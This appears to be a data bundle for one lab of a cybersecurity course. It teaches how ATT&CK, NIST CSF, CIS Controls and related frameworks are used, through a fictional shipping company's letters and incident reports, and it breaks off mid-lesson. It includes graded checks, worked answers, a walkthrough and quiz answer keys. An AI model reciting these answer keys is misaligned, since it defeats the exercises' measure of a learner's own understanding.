import"./chunk.JYSITELL.js";var o={id:"24-frameworks",number:24,title:"Frameworks and careers",tagline:"Say what happened so that everybody understands it, and find your place in this work.",skills:["Cyber kill chain","MITRE ATT&CK","Mapping events","Coverage maps","D3FEND","Detection rules","Pyramid of pain","Diamond model","NIST CSF 2.0","CIS Controls","Reports","Work roles","Portfolio and CV","Interviews"],summary:"Attackers, defenders, managers and employers need common words. Here you learn the maps and lists that security people use all over the world, on real cases of a small shipping company. Then you look at the jobs behind them, and prepare your own way there.",qc:[18,18,18,14,9,9,5],labs:[{schema_version:1,id:"01-why-frameworks",title:"One language for security",summary:"Four companies tell the same story, and every time it sounds different. Find out what common names are good for, which framework answers which question, and what none of them can promise.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["frameworks","mitre att&ck","nist csf","cis controls","kill chain","d3fend","nice"],objectives:["Explain why security people use common names","Choose the framework that answers a question","Tell a description, a goal, a to-do list and a duty apart","Recognise promises that no framework makes"],standards:{mitre_attack:["T1566.001","T1059.001","T1078","T1486"],nist:["CSWP 29","SP 800-181r1"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["mailbox","terminal","atlas","lanes","dossier","guide"],open:["mailbox"],banner:!1,notify:{title:"Three letters before nine",body:"Mary: The insurer, a customer and the harbour association want to know how safe we are. They all use other words. Can you tell me what they mean? Their mails are in your mailbox.",icon:"mailbox"},files:[{path:"/home/learner/reports/README",age:0,content:`Four short reports from members of the harbour association.
The names of the companies are invented by the association.
`},{path:"/home/learner/reports/seaham.txt",age:2,content:`Report of Seaham Freight

The attack began with phishing (T1566.001).
The attachment started PowerShell (T1059.001).
The program came back after every restart through a Run key (T1547.001).
On the third day the file server was encrypted (T1486).
`},{path:"/home/learner/reports/tidewell.txt",age:3,content:`Report of Tidewell Boats

A clerk opened an infected attachment of an e-mail.
A hidden script loaded something from the internet.
Two days later nobody could open a file any more, and there was a note on every desktop.
`},{path:"/home/learner/reports/calder.txt",age:5,content:`Report of Calder Marine

Vector: maldoc via SMTP (T1566.001), opened by a user in accounts (T1204.002).
Post-ex: local account discovery (T1087.001), collection with 7-Zip (T1560.001).
Exfil to a public storage service (T1567.002), 2.1 GB.
`},{path:"/home/learner/reports/moorfield.txt",age:6,content:`Report of Moorfield Crane Hire

Somebody signed in to our remote access with a real password (T1078).
He went on to the file server with Remote Desktop (T1021.001).
Then everything was locked, and he wanted money for the key (T1486).
`}],risk:{mail:{external:!0,messages:[{id:"insurer",name:"Harbour Mutual",addr:"cyber@harbour-mutual.example",ip:"192.0.2.61",date:"Wed 18 Nov 2026 08:05",subject:"Your contract for next year",why:"This mail is genuine. Mary knows the sender.",body:`Dear Harbourline,

for the new contract we need a picture of your whole security: who is responsible, what you protect, how you notice an attack, and how you would come back after it. **Where do you stand today, and where do you want to be in a year?**

We do not need technical details. Two pages for the management are enough.

Harbour Mutual`},{id:"customer",name:"Northgate Foods",addr:"security@northgate-foods.example",ip:"192.0.2.74",date:"Wed 18 Nov 2026 08:21",subject:"Question of our security team",why:"This mail is genuine. Northgate is a customer since 2019.",body:`Hello,

last month a group attacked three carriers in our region. We know how these people work: false attachments, PowerShell, scheduled tasks, Remote Desktop.

**Which of these ways of attack would you notice?** A list with the usual numbers helps us most.

Northgate Foods, security`},{id:"harbour",name:"Harbour association",addr:"office@harbour-association.example",ip:"192.0.2.19",date:"Wed 18 Nov 2026 08:40",subject:"Where should small members begin?",why:"This mail is genuine.",body:`Dear members,

many of you are small and have nobody for security. You ask us every week: **what should we do first, second and third?** Has one of you worked with a list like that?

We would like to recommend one at the meeting in December.

Harbour association`},{id:"mary",name:"Mary Oakley",addr:"mary.oakley@harbourline.lab",date:"Wed 18 Nov 2026 09:20",after:"case.solved >= 3",subject:"Which one do we need?",why:"This is really Mary.",body:`Thank you, now I know what they want.

But tell me honestly: there are so many of these things. Which one do **we** need? Shall I buy the largest one, so that it is done?

Mary`,replies:[{id:"big",label:"Take ATT&CK, it has the most entries",text:"Let us take ATT&CK. It has more than 200 techniques, so nothing is missing.",then:"Mary: 200 techniques? And what do I do with them on Monday?"},{id:"question",label:"First the question, then the framework",text:"None of them is a product. Each one answers one kind of question. For the insurer we describe our goals, for Northgate we name what we can notice, and for our own work next week we take a short list in a good order. Most of it is free.",then:"Mary: That I can explain to the others. So we begin with the question. Good."},{id:"none",label:"None, we have a firewall",text:"We do not need any of this. We have a firewall and an antivirus.",then:"Mary: And what do I write to the insurer?"}]}]},dossier:{title:"Letters and promises",judge:"Your answer",empty:"Choose a letter or a promise.",items:[{id:"insurer",name:"Letter: the insurer",sub:"Harbour Mutual, two pages for the management",tabs:[{t:"What they want",body:"They want to see the whole security of a company, in words that a manager understands. And they want two pictures: today, and in a year."}],ask:[{id:"d",label:"What do we send them?",options:["A list of ATT&CK numbers","A profile with the six functions of the NIST CSF","The first six CIS Controls","The kill chain of the last attack"],want:["A profile with the six functions of the NIST CSF"],yes:"The CSF has exactly this: a profile of today and a profile of the goal. You make one in lab 8.",no:{"A list of ATT&CK numbers":"Two hundred technical numbers say nothing about who is responsible or how you come back.",any:"They ask about the whole company, today and in a year. Which framework sorts goals?"}}]},{id:"customer",name:"Letter: the customer",sub:"Northgate Foods, security team",tabs:[{t:"What they want",body:'They know how a certain group works, and ask which of these ways you would notice. The "usual numbers" look like this: T1566.001.'}],ask:[{id:"d",label:"What do we send them?",options:["The names of our firewall and our antivirus","A profile with the six functions of the NIST CSF","A list of ATT&CK techniques that we can notice","A list of the jobs in our team"],want:["A list of ATT&CK techniques that we can notice"],yes:"Attack and defence meet at the same number. You make such a map in lab 5.",no:"They speak about ways of attack. In which framework do these have numbers?"}]},{id:"harbour",name:"Letter: the harbour association",sub:"Small companies without a security team",tabs:[{t:"What they want",body:"First, second, third. They need steps in a sensible order that a small company can really do."}],ask:[{id:"d",label:"What do we recommend?",options:["The CIS Controls, first group","All techniques of ATT&CK, from left to right","D3FEND, from A to Z","Nothing, everybody must find his own way"],want:["The CIS Controls, first group"],yes:"The CIS Controls have a first group that is made for small companies. Lab 9 is about it.",no:"Look for the framework that says what to do first."}]},{id:"cert",name:"Promise 1: certified",sub:"From an advertisement",tabs:[{t:"The text",body:'"Our product **Wallkeeper** is officially MITRE ATT&CK certified. With it, your company meets ATT&CK completely."'}],ask:[{id:"d",label:"What is wrong with it?",options:["Nothing, that is a good sign","ATT&CK describes attackers. A company cannot meet it, and it gives no certificate to products","Only the price is missing"],want:["ATT&CK describes attackers. A company cannot meet it, and it gives no certificate to products"],no:"What does ATT&CK describe: what a company must do, or what attackers do?"}]},{id:"full",name:"Promise 2: all green",sub:"From a presentation",tabs:[{t:"The text",body:'"We cover **100 per cent** of all techniques. All fields of the map are green. So you can sleep well."'}],ask:[{id:"d",label:"What do you ask?",options:["How a green field was tested, and in how many ways the technique can be done","Whether the map is also available in blue","Whether the map can be printed for the office"],want:["How a green field was tested, and in how many ways the technique can be done"],yes:"One technique can be done in many ways. One rule that finds one of them does not make the field green. MITRE itself says that full coverage of its list guarantees nothing.",no:"What must have happened before somebody may paint a field green?"}]},{id:"safe",name:"Promise 3: therefore safe",sub:"From a letter to customers",tabs:[{t:"The text",body:'"We follow the NIST Cybersecurity Framework. **Therefore** your data cannot be stolen from us."'}],ask:[{id:"d",label:"What is wrong with it?",options:["The CSF is only for authorities","A framework helps to think of everything. It does not stop anybody","The CSF is too old for such a promise"],want:["A framework helps to think of everything. It does not stop anybody"],no:'The framework is used by all kinds of companies, and version 2.0 is from 2024. Look at the word "therefore".'}]}]}},frames:{resume:{letters:{cases:["insurer","customer","harbour"]}},lanes:[{id:"which",title:"Which one answers it?",lead:"Eight questions from the working week. Put each one to the framework that answers it.",cols:[{id:"kc",t:"Kill chain",sub:"Steps of an attack"},{id:"att",t:"ATT&CK",sub:"Ways of attack"},{id:"d3",t:"D3FEND",sub:"Ways of defence"},{id:"csf",t:"NIST CSF",sub:"Goals of a company"},{id:"cis",t:"CIS Controls",sub:"Measures in order"},{id:"nice",t:"NICE",sub:"Work and skills"}],count:!1,cards:[{id:"far",t:"How far did he get?",sub:"He was stopped before he could settle in",want:"kc",no:"Think of a chain of steps, from the first look to the goal."},{id:"how",t:"How exactly did he get the passwords?",sub:"He tried one password on all accounts",want:"att",no:"This asks for one exact way of attack."},{id:"group",t:"Which tricks does this group use?",sub:"We want to compare two groups",want:"att",no:"Where do ways of attack have numbers, so that you can compare?"},{id:"against",t:"What can we set against password spraying?",sub:"We look for ideas for the defence",want:"d3",no:"You know the attack already. Which framework collects defences?"},{id:"whole",t:"Have we forgotten a whole area?",sub:"For example, who decides, or how we come back",want:"csf",no:"It is about the whole company, not about one attack."},{id:"manage",t:"How do we explain our security to the management?",sub:"In six words, on one page",want:"csf",no:"Six words, one page: Govern, Identify, Protect, Detect, Respond, Recover."},{id:"monday",t:"What do we do on Monday?",sub:"We are twelve people and have done nothing yet",want:"cis",no:"You need a list with an order, the first things first."},{id:"job",t:"What must a new colleague be able to do?",sub:"We write a job advertisement",want:"nice",no:"This one is about people and their work."}]},{id:"kind",title:"What kind of text is it?",lead:"Some texts describe, some set goals, some tell you what to do, and some you must obey. Sort them.",cols:[{id:"describe",t:"Describes",sub:"What attackers do"},{id:"goal",t:"Sets goals",sub:"What should be true, not how"},{id:"todo",t:"Says what to do",sub:"Concrete measures"},{id:"must",t:"You must",sub:"Law or contract"}],count:!1,cards:[{id:"attack",t:"ATT&CK",sub:'"Adversaries may send ..."',want:"describe",no:"Who acts in these sentences: you or the attacker?"},{id:"chain",t:"Cyber kill chain",sub:"Seven steps of an intrusion",want:"describe",no:"It tells how an attack runs."},{id:"csf",t:"NIST CSF 2.0",sub:'"Backups of data are created, protected, maintained, and tested"',want:"goal",no:"It says what should be true. It does not say with which program, or how often."},{id:"cis",t:"CIS Controls",sub:'"Do it every week", "after 45 days"',want:"todo",no:"Numbers of days, clear tasks: is that a goal or a measure?"},{id:"gdpr",t:"GDPR",sub:"Report a breach within 72 hours, where feasible",want:"must",no:"What happens to a company in Europe that does not do it?"},{id:"contract",t:"The contract with Northgate",sub:'"The carrier shall inform us within 24 hours"',want:"must",no:"Both sides have signed it."}]}]}},checks:[{id:"mails",title:"Read the three letters in the **Mailbox**: the insurer, the customer and the harbour association",type:"simulated_state",condition:"mail.insurer.read && mail.customer.read && mail.harbour.read",see:{t:"Six frameworks, six questions",id:"s-six-frameworks-six-questions"},near:[{k:"if",cond:"mail.insurer.read && mail.customer.read",html:"One is missing: the letter of the harbour association."},{k:"if",cond:"mail.insurer.read",html:"Good. Now the other two letters."}],hints:["The Mailbox is open already. Three letters came before nine o&#39;clock.","Open all three: <code>Harbour Mutual</code>, <code>Northgate Foods</code> and <code>Harbour association</code>."],learnHtml:"Three people ask how safe Harbourline is, and each of them means something else. Do not think about solutions yet. While you read, look for the one sentence in bold: what does this person really want to know?",answer:{steps:["Open all three: <code>Harbour Mutual</code>, <code>Northgate Foods</code> and <code>Harbour association</code>."]},titleHtml:"Read the three letters in the <strong>Mailbox</strong>: the insurer, the customer and the harbour association"},{id:"letters",title:"What do they want? Answer the three letters in **Letters and promises**",detail:"The window has the icon of a folder. In the list, choose the entries that begin with *Letter*",type:"simulated_state",condition:"case.insurer == ok && case.customer == ok && case.harbour == ok",see:{t:"Six frameworks, six questions",id:"s-six-frameworks-six-questions"},near:[{k:"if",cond:"case.insurer == ok && case.customer == ok",html:"Two are right. What helps small companies that want to begin?"},{k:"if",cond:"case.customer == ok",html:"Right for Northgate. The insurer does not want to read technical numbers."}],hints:["Open the window <code>Letters and promises</code>. The first three entries are the letters.","The insurer wants today and in a year, for the management. Northgate wants &quot;the usual numbers&quot;. The association asks for first, second and third.","Insurer: the profile of the NIST CSF. Customer: ATT&amp;CK techniques that we can notice. Association: CIS Controls, first group."],learnHtml:"One wants to see the whole company, one asks about ways of attack, and one looks for a good order of work. These are three different questions, so they need three different frameworks. The table in the lesson helps.",answer:{steps:["Insurer: the profile of the NIST CSF.","Customer: ATT&amp;CK techniques that we can notice.","Association: CIS Controls, first group."]},titleHtml:"What do they want? Answer the three letters in <strong>Letters and promises</strong>",detailHtml:"The window has the icon of a folder. In the list, choose the entries that begin with <em>Letter</em>"},{id:"word",title:"The harbour association has collected four reports. In how many of them does the word *phishing* stand?",detail:"Folder: `~/reports`",type:"answer_submitted",prompt:"Number",accept:["1","one"],see:{t:"The same story in four versions",id:"s-the-same-story-in-four-versions"},near:[{k:"ans",v:"4",html:"Four is the number of reports. Search for the word in them."},{k:"ans",v:"0",html:"Use <code>-i</code>, so that Phishing and phishing are both found."},{k:"prog",name:"grep"}],hints:["<code>grep</code> with <code>-i</code> ignores big and small letters, and with <code>-l</code> it shows only the names of the files.","<code>grep -il phishing ~/reports/*.txt</code>","Only seaham.txt has the word. The answer is <strong>1</strong>."],learnHtml:"Here you see why common names were invented. You want to know how often phishing happened, so you search for the word. It is a natural first idea, and it gives a wrong picture.",answer:{v:"1"},titleHtml:"The harbour association has collected four reports. In how many of them does the word <em>phishing</em> stand?",detailHtml:"Folder: <code>~/reports</code>"},{id:"mail",title:"Read all four. In how many cases did the attack really begin with a mail and its attachment?",type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"The same story in four versions",id:"s-the-same-story-in-four-versions"},near:[{k:"ans",v:"4",html:"Read the first sentence of Moorfield again. There was no mail."},{k:"ans",v:"2",html:"One report hides it behind jargon: &quot;maldoc via SMTP&quot;."},{k:"ans",v:"1",html:"This is what the search for the word said. Read what happened."}],hints:["<code>cat ~/reports/*.txt</code> shows all four.","Seaham: phishing. Tidewell: an infected attachment. Calder: maldoc via SMTP. And Moorfield?","Moorfield began with a stolen password. So the answer is <strong>3</strong>."],learnHtml:"Now use your head instead of a search. Read the first sentence of each report, and ask: did it begin with a mail that had a file? Watch out for jargon. A <em>maldoc</em> is a malicious document, and <em>SMTP</em> is the protocol for mail.",answer:{v:"3"},titleHtml:"Read all four. In how many cases did the attack really begin with a mail and its attachment?"},{id:"number",title:"Now search for a number instead of a word: how many reports have `T1566.001`?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"The same story in four versions",id:"s-the-same-story-in-four-versions"},near:[{k:"ans",v:"3",html:"Three began with a mail, but one of the writers did not use numbers."},{k:"prog",name:"grep"}],hints:["The same command as before, with the number instead of the word.","<code>grep -l T1566.001 ~/reports/*.txt</code>","seaham.txt and calder.txt: <strong>2</strong>."],learnHtml:"Two of the writers added a number in brackets. For these two it does not matter which words they chose. This is the whole idea: agree on the number, then write in your own way.",answer:{v:"2"},titleHtml:"Now search for a number instead of a word: how many reports have <code>T1566.001</code>?"},{id:"both",title:"Which number stands in the report of Seaham and also in the report of Moorfield?",type:"answer_submitted",prompt:"T....",accept:["T1486"],see:{t:"The same story in four versions",id:"s-the-same-story-in-four-versions"},near:[{k:"ans",v:"T1566.001",html:"This one is in Seaham and Calder. We look for Seaham and Moorfield."},{k:"prog",name:"grep"}],hints:["Show only the numbers of a file: <code>grep -oE &#39;T[0-9]{4}(\\.[0-9]{3})?&#39; ~/reports/seaham.txt</code>","Do it for <code>moorfield.txt</code> as well, and compare the two lists.","Both have <strong>T1486</strong>. In the library it is called Data Encrypted for Impact: ransomware."],learnHtml:"Seaham was tricked by a mail, Moorfield lost a password. The beginnings are different, but the two reports have one number in common. Find it, and you know what both of them suffered at the end.",answer:{v:"T1486"},titleHtml:"Which number stands in the report of Seaham and also in the report of Moorfield?"},{id:"tidewell",title:"Tidewell used no numbers. Which one belongs to its first sentence, *a clerk opened an infected attachment of an e-mail*?",detail:"Look at the other reports, or search the **Technique Library** for the word attachment",type:"answer_submitted",prompt:"T....",accept:["T1566.001","T1204.002"],see:{t:"The same story in four versions",id:"s-the-same-story-in-four-versions"},near:[{k:"ans",v:"T1566",html:"The right family. The sentence says that there was an attachment, so you can be more exact."},{k:"ans",v:"T1566.002",html:"This is phishing with a link. Here it was a file."},{k:"ans",v:"T1059.001",html:"This is PowerShell. It belongs to the second sentence, perhaps."}],hints:["Two other reports began in the same way. Which number did they write?","In the Technique Library, search for <code>attachment</code>.","It is <strong>T1566.001</strong>, Spearphishing Attachment. T1204.002, Malicious File, is right as well: it stands for the moment in which the clerk opens it."],learnHtml:"The report of Tidewell is well written, but nobody will ever find it with a search. Help them: which number belongs to the first sentence? This is called <strong>mapping</strong>, and you will do a lot of it in lab 4.",answer:{v:"T1566.001"},titleHtml:"Tidewell used no numbers. Which one belongs to its first sentence, <em>a clerk opened an infected attachment of an e-mail</em>?",detailHtml:"Look at the other reports, or search the <strong>Technique Library</strong> for the word attachment"},{id:"boards",title:"Which framework answers which question? Sort the first board in the **Sorting Board**",type:"simulated_state",condition:"lane.which == ok",see:{t:"Six frameworks, six questions",id:"s-six-frameworks-six-questions"},near:[{k:"if",cond:"lane.which.n >= 6",html:"Nearly. Look at the cards with a red border."},{k:"if",cond:"lane.which.n >= 3",html:"Good start. For each card ask: attacker, defence, company or people?"}],hints:["Is the question about an attacker, about a defence, about the company, or about people?","ATT&amp;CK gets two cards, the NIST CSF gets two cards, and all others get one.","&quot;How far&quot;: kill chain. &quot;How exactly&quot; and &quot;Which tricks&quot;: ATT&amp;CK. &quot;What can we set against&quot;: D3FEND. &quot;Forgotten a whole area&quot; and &quot;explain to the management&quot;: NIST CSF. &quot;Monday&quot;: CIS Controls. &quot;New colleague&quot;: NICE."],learnHtml:"Eight questions as they come up in a normal week. Take a card, then choose the column, or drag it there. Read the small text on the card. If a card is wrong, the line in the middle tells you what to think about.",answer:{steps:["&quot;How far&quot;: kill chain. &quot;How exactly&quot; and &quot;Which tricks&quot;: ATT&amp;CK. &quot;What can we set against&quot;: D3FEND. &quot;Forgotten a whole area&quot; and &quot;explain to the management&quot;: NIST CSF. &quot;Monday&quot;: CIS Controls. &quot;New colleague&quot;: NICE."]},titleHtml:"Which framework answers which question? Sort the first board in the <strong>Sorting Board</strong>"},{id:"kinds",title:"And what kind of text is it? Sort the second board",type:"simulated_state",condition:"lane.kind == ok",see:{t:"Describe, aim, do, must",id:"s-describe-aim-do-must"},near:[{k:"if",cond:"lane.kind.csf == todo",html:"The sentence about backups says what should be true. Does it say how, and how often?"},{k:"if",cond:"lane.kind.n >= 4",html:"Nearly. Look at the red cards."}],hints:["Choose the tab <code>What kind of text is it?</code> at the top of the Sorting Board.","Read the quotes on the cards. Who acts in them, and is there a choice?","ATT&amp;CK and kill chain: Describes. NIST CSF: Sets goals. CIS Controls: Says what to do. GDPR and the contract: You must."],learnHtml:"The second board is about the texts themselves. This matters in practice: somebody who treats a description like a duty wastes a lot of work, and somebody who treats a duty like a recommendation gets into trouble.",answer:{steps:["ATT&amp;CK and kill chain: Describes.","NIST CSF: Sets goals.","CIS Controls: Says what to do.","GDPR and the contract: You must."]},titleHtml:"And what kind of text is it? Sort the second board"},{id:"version",title:"These lists change. Which version of ATT&CK does the **Technique Library** have?",detail:"Page *About*",type:"answer_submitted",prompt:"Version",accept:["20.2","v20.2","version 20.2"],see:{t:"What no framework can do",id:"s-what-no-framework-can-do"},near:[{k:"ans",v:"20",html:"This is the large version. Write the number after the point as well."},{k:"ans",v:"15",html:"This is the number of tactics."}],hints:["Open the <code>Technique Library</code>. At the top there are five pages.","The page <code>About</code> has the version and all the counts.","It is version <strong>20.2</strong>."],learnHtml:"A map from last year shows old roads. ATT&amp;CK gets a new version about every half year. Numbers are added, move, or are replaced. So a serious report always says which version it used. Look up which one you have here.",answer:{v:"20.2"},titleHtml:"These lists change. Which version of ATT&amp;CK does the <strong>Technique Library</strong> have?",detailHtml:"Page <em>About</em>"},{id:"promises",title:"Three promises from advertisements. What is wrong with each of them? Answer in **Letters and promises**",type:"simulated_state",condition:"case.cert == ok && case.full == ok && case.safe == ok",see:{t:"What no framework can do",id:"s-what-no-framework-can-do"},near:[{k:"if",cond:"case.cert == ok && case.full == ok",html:"The last one: look at the word &quot;therefore&quot;."},{k:"if",cond:"case.cert == ok",html:"Right. Now the two other promises."}],hints:["They are in <code>Letters and promises</code>, below the letters.","Remember: ATT&amp;CK describes attackers. One green field can mean one rule or a hundred. And no list stops anybody.","Promise 1: ATT&amp;CK gives no certificate. Promise 2: ask how a green field was tested. Promise 3: a framework helps to think of everything, it does not stop anybody."],learnHtml:"Frameworks are free, so other people like to earn money with their names. Three sentences from advertisements and letters. Each one sounds good, and each one has a hole. Whoever can find it is worth a lot to a company.",answer:{steps:["Promise 1: ATT&amp;CK gives no certificate.","Promise 2: ask how a green field was tested.","Promise 3: a framework helps to think of everything, it does not stop anybody."]},titleHtml:"Three promises from advertisements. What is wrong with each of them? Answer in <strong>Letters and promises</strong>"},{id:"mary",title:"Mary has written again. Answer her question in the **Mailbox**",type:"simulated_state",condition:"mail.mary.reply == question",see:{t:"Six frameworks, six questions",id:"s-six-frameworks-six-questions"},near:[{k:"if",cond:"mail.mary.reply == big",html:"The most entries are not the best answer. Read what Mary wrote back, and choose again."},{k:"if",cond:"mail.mary.reply == none",html:"And what shall she write to the insurer? Choose again."}],hints:["Her mail came after you had answered the letters. Press <code>Reply</code>.","The size of a framework is no quality. What did you do yourself, before you chose one?","Choose <code>First the question, then the framework</code>."],learnHtml:"Mary has understood the letters, and now she wants to buy a framework, best the largest one. It is a normal reaction of somebody who has to decide. Give her an answer with which she can work.",answer:{steps:["Choose <code>First the question, then the framework</code>."]},titleHtml:"Mary has written again. Answer her question in the <strong>Mailbox</strong>"}],flags:[],quiz:[{id:"q1",prompt:"Two companies were attacked in the same way, but their reports use different words. What do numbers such as T1566.001 change?",options:["The attack can be repeated by everybody who knows the number","The number tells the police who did it","Everybody who searches for the number finds both reports","The reports get shorter, because the text is not needed any more"],correct:2,explanation:"A number means the same everywhere, in every language and in every program. The text is still needed, because it tells what exactly happened here.",promptHtml:"Two companies were attacked in the same way, but their reports use different words. What do numbers such as T1566.001 change?",optionsHtml:["The attack can be repeated by everybody who knows the number","The number tells the police who did it","Everybody who searches for the number finds both reports","The reports get shorter, because the text is not needed any more"],explHtml:"A number means the same everywhere, in every language and in every program. The text is still needed, because it tells what exactly happened here."},{id:"q2",prompt:"Which framework would you use to show the management where the company stands today and where it should be in a year?",options:["The cyber kill chain","NIST CSF","ATT&CK","D3FEND"],correct:1,explanation:"The CSF sorts the goals of a whole company into six functions, and it has profiles for today and for the target.",promptHtml:"Which framework would you use to show the management where the company stands today and where it should be in a year?",optionsHtml:["The cyber kill chain","NIST CSF","ATT&amp;CK","D3FEND"],explHtml:"The CSF sorts the goals of a whole company into six functions, and it has profiles for today and for the target."},{id:"q3",prompt:'Somebody sells a product that is "certified by ATT&CK". What do you think?',options:["It is only valid in the United States, because MITRE is an American organisation","Good, then it finds all techniques of the list without further work","It must be new, because the certificate came with version 20","There is no such certificate, ATT&CK only describes attacks"],correct:3,explanation:"ATT&CK is a free collection of observations. Nobody can pass or fail it.",promptHtml:"Somebody sells a product that is &quot;certified by ATT&amp;CK&quot;. What do you think?",optionsHtml:["It is only valid in the United States, because MITRE is an American organisation","Good, then it finds all techniques of the list without further work","It must be new, because the certificate came with version 20","There is no such certificate, ATT&amp;CK only describes attacks"],explHtml:"ATT&amp;CK is a free collection of observations. Nobody can pass or fail it."},{id:"q4",prompt:"What is the difference between a law such as the GDPR and a framework such as the NIST CSF?",options:["There is none, both are only recommendations","A law must be obeyed, a framework is chosen","The law is always more technical","Frameworks are only for companies with more than 250 people"],correct:1,explanation:"Nobody forces a private company to use the CSF, unless a contract, a customer or a regulator asks for it. A law applies without being asked.",promptHtml:"What is the difference between a law such as the GDPR and a framework such as the NIST CSF?",optionsHtml:["There is none, both are only recommendations","A law must be obeyed, a framework is chosen","The law is always more technical","Frameworks are only for companies with more than 250 people"],explHtml:"Nobody forces a private company to use the CSF, unless a contract, a customer or a regulator asks for it. A law applies without being asked."},{id:"q5",prompt:"A company has nobody for security and wants to begin next week. What helps most?",options:["The definitions of D3FEND","A short list of measures in a good order, such as the first group of the CIS Controls","A complete map of all ATT&CK techniques, printed and on the wall","A second insurance"],correct:1,explanation:"Descriptions of attacks are useful later. At the beginning, a few basic measures stop most of the everyday attacks.",promptHtml:"A company has nobody for security and wants to begin next week. What helps most?",optionsHtml:["The definitions of D3FEND","A short list of measures in a good order, such as the first group of the CIS Controls","A complete map of all ATT&amp;CK techniques, printed and on the wall","A second insurance"],explHtml:"Descriptions of attacks are useful later. At the beginning, a few basic measures stop most of the everyday attacks."}],groups:[{title:"Three letters",checks:["mails","letters"]},{title:"Four reports, one trick",checks:["word","mail","number","both","tidewell"]},{title:"Which one for what",checks:["boards","kinds"]},{title:"Read it critically",checks:["version","promises","mary"]}],walk:`<ol>
<li>Mailbox: open the letters of Harbour Mutual, Northgate Foods and the harbour association.</li>
<li>Letters and promises: insurer, a CSF profile. Customer, a list of ATT&amp;CK techniques. Association, the CIS Controls, first group.</li>
<li><code>grep -il phishing ~/reports/*.txt</code>: only seaham.txt, so 1.</li>
<li><code>cat ~/reports/*.txt</code>: Seaham, Tidewell and Calder began with an attachment, so 3.</li>
<li><code>grep -l T1566.001 ~/reports/*.txt</code>: seaham.txt and calder.txt, so 2.</li>
<li>T1486 stands in both reports: the files were encrypted.</li>
<li>Tidewell: T1566.001, or T1204.002 for the opening of the file.</li>
<li>Sorting Board, first board: two cards each for ATT&amp;CK and for the CSF, one for each of the others.</li>
<li>Second board: ATT&amp;CK and kill chain describe, the CSF sets goals, the CIS Controls say what to do, GDPR and contract demand.</li>
<li>Technique Library, page About: version 20.2.</li>
<li>Letters and promises: the three entries that begin with Promise.</li>
<li>Mailbox: answer Mary with &quot;First the question, then the framework&quot;.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Why security people give attacks numbers and names</li>
<li>Six frameworks, and the question that each one answers</li>
<li>The difference between describing, setting a goal, giving a task and demanding</li>
<li>What no framework can promise</li>
</ul>
<h2 id="s-the-same-story-in-four-versions">The same story in four versions</h2>
<p>Imagine four people who saw the same accident. One says &quot;he was hit from behind&quot;, one says &quot;rear collision&quot;, one draws a picture, and one says &quot;it was terrible&quot;. All four are right. But try to count how many accidents of this kind there were.</p>
<p>Security had this problem for years. <em>Phishing with attachment</em>, <em>malicious document</em>, <em>maldoc via SMTP</em>, <em>an infected mail</em>: four names for one trick. Whoever searches for one of them does not find the other three.</p>
<p>A <strong>framework</strong> solves this. It is a common order for a subject: names, groups and rules that many people agree on. In the framework <strong>MITRE ATT&amp;CK</strong>, this trick has the number <strong>T1566.001</strong>. It means the same in every language, in every report and in every program.</p>
<p>You find numbers in a text with <code>grep</code>:</p>
<pre><code>grep -il phishing ~/reports/*.txt       which files have this word? (-i: big or small letters, -l: only names)
grep -l T1566.001 ~/reports/*.txt       which files have this number?
grep -oE &#39;T[0-9]{4}(\\.[0-9]{3})?&#39; FILE  show only the numbers
</code></pre>
<p>A number does not replace the text. It says <em>what kind</em> of thing happened. The text says what happened <em>here</em>.</p>
<h2 id="s-six-frameworks-six-questions">Six frameworks, six questions</h2>
<p>You do not learn frameworks by heart. You learn which question each of them answers.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Framework</th>
<th>The question</th>
<th>Who keeps it</th>
<th>In this module</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Cyber kill chain</strong></td>
<td>How far did the attacker get?</td>
<td>Lockheed Martin, a company, 2011</td>
<td>Lab 2</td>
</tr>
<tr>
<td><strong>MITRE ATT&amp;CK</strong></td>
<td>What exactly did he do, and how?</td>
<td>MITRE, a non-profit organisation</td>
<td>Labs 3 to 5</td>
</tr>
<tr>
<td><strong>MITRE D3FEND</strong></td>
<td>What can we set against it?</td>
<td>MITRE</td>
<td>Lab 6</td>
</tr>
<tr>
<td><strong>NIST CSF</strong></td>
<td>What does a company need as a whole, and where are we?</td>
<td>NIST, an agency of the US government</td>
<td>Lab 8</td>
</tr>
<tr>
<td><strong>CIS Controls</strong></td>
<td>What do we do first?</td>
<td>Center for Internet Security, a non-profit organisation</td>
<td>Lab 9</td>
</tr>
<tr>
<td><strong>NICE Framework</strong></td>
<td>Which work is there, and what must people know for it?</td>
<td>NIST</td>
<td>Labs 11 and 12</td>
</tr>
</tbody></table></div>
<p>There are more. <strong>PTES</strong> and the <strong>WSTG</strong> describe how to test, and have their place in the module about penetration testing. <strong>ISO/IEC 27001</strong> is a standard against which a company can be checked and get a certificate.</p>
<p>All six in the table can be used without paying. You read them on the websites of their owners.</p>
<h2 id="s-describe-aim-do-must">Describe, aim, do, must</h2>
<p>The word framework is used for very different texts. Before you use one, ask what kind of text it is:</p>
<ul>
<li><strong>It describes.</strong> ATT&amp;CK and the kill chain tell you what <em>attackers</em> do. They do not ask you to do anything.</li>
<li><strong>It sets goals.</strong> The CSF says what should be true: &quot;Backups of data are created, protected, maintained, and tested&quot;. It does not say with which program and how often.</li>
<li><strong>It says what to do.</strong> The CIS Controls give tasks, many of them with a number: every week, after 45 days.</li>
<li><strong>You must.</strong> A law such as the GDPR, or a contract that somebody has signed. Here it is not enough to have a good reason for not doing it.</li>
</ul>
<p>So nobody can &quot;meet&quot; ATT&amp;CK or be &quot;certified&quot; for it. That would be like meeting a dictionary.</p>
<p>They fit together well. The CSF says: notice attacks. ATT&amp;CK says which ones exist. D3FEND gives ideas how. The CIS Controls say what to do about it on Monday.</p>
<h2 id="s-what-no-framework-can-do">What no framework can do</h2>
<p>Three promises that you will hear, and that are wrong:</p>
<ol>
<li><strong>&quot;Certified by ATT&amp;CK.&quot;</strong> There is no such certificate for a product. MITRE has tested products in public, and publishes what they saw. That is a report, not a stamp.</li>
